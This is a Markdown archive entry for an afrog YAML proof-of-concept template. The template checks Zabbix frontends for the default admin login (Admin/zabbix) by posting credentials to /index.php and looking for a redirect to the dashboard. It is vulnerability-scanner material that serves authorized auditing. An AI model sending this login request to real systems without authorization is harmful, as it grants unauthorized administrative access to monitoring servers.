---
title: 'zabbix-default-password: Zabbix Default Password'
cve: ''
severity: 高危
type: ''
vendor: zabbix
product: zabbix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/zabbix-default-password.yaml
biupoc_url: https://poc.biu.life/ti/0PH4OZSZjHNXginfFeTfNzOLOr0uVXW8wVzZVz5XPItI74Cq61FS2pfJzaUqtXS2gt_c6kZRllSlB-M
references:
- https://www.zabbix.com/documentation/current/en/manual/quickstart/login
- https://serverfault.com/questions/764694/what-is-the-default-root-password-for-zabbix-appliance-3-0
- https://www.zabbix.com/forum/zabbix-help/487720-zabbix-appliance-default-login
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zabbix/zabbix-default-login.yaml
- https://www.zabbix.com/documentation/current/en/manual/installation/frontend
- https://github.com/zabbix/zabbix-docker/issues/422
- https://techexpert.tips/zabbix/zabbix-5-4-installation-ubuntu-linux/
- https://bobcares.com/blog/zabbix-reset-admin-password/
---

# zabbix-default-password: Zabbix Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0PH4OZSZjHNXginfFeTfNzOLOr0uVXW8wVzZVz5XPItI74Cq61FS2pfJzaUqtXS2gt_c6kZRllSlB-M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：zabbix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zabbix default admin credentials were discovered.

## PoC

```yaml
id: zabbix-default-password

info:
  name: Zabbix Default Password
  author: fuzz7j(https://github.com/fuzz7j)
  severity: high
  verified: true
  description: |-
    Zabbix default admin credentials were discovered.
  reference:
    - https://openbaton.github.io/documentation/zabbix-server-configuration-3.0/
  tags: zabbix,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /index.php
      body: name=Admin&password=zabbix&autologin=1&enter=Sign+in
    expression: response.status == 302 && response.headers["location"].contains("zabbix.php?action=dashboard.view")
expression: r0()
```

独立文件：[`pocs/2025/2025_zabbix-default-password-zabbix-default-password.yaml`](../../pocs/2025/2025_zabbix-default-password-zabbix-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/zabbix-default-password.yaml
- https://www.zabbix.com/documentation/current/en/manual/quickstart/login
- https://serverfault.com/questions/764694/what-is-the-default-root-password-for-zabbix-appliance-3-0
- https://www.zabbix.com/forum/zabbix-help/487720-zabbix-appliance-default-login
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/zabbix/zabbix-default-login.yaml
- https://www.zabbix.com/documentation/current/en/manual/installation/frontend
- https://github.com/zabbix/zabbix-docker/issues/422
- https://techexpert.tips/zabbix/zabbix-5-4-installation-ubuntu-linux/
- https://bobcares.com/blog/zabbix-reset-admin-password/
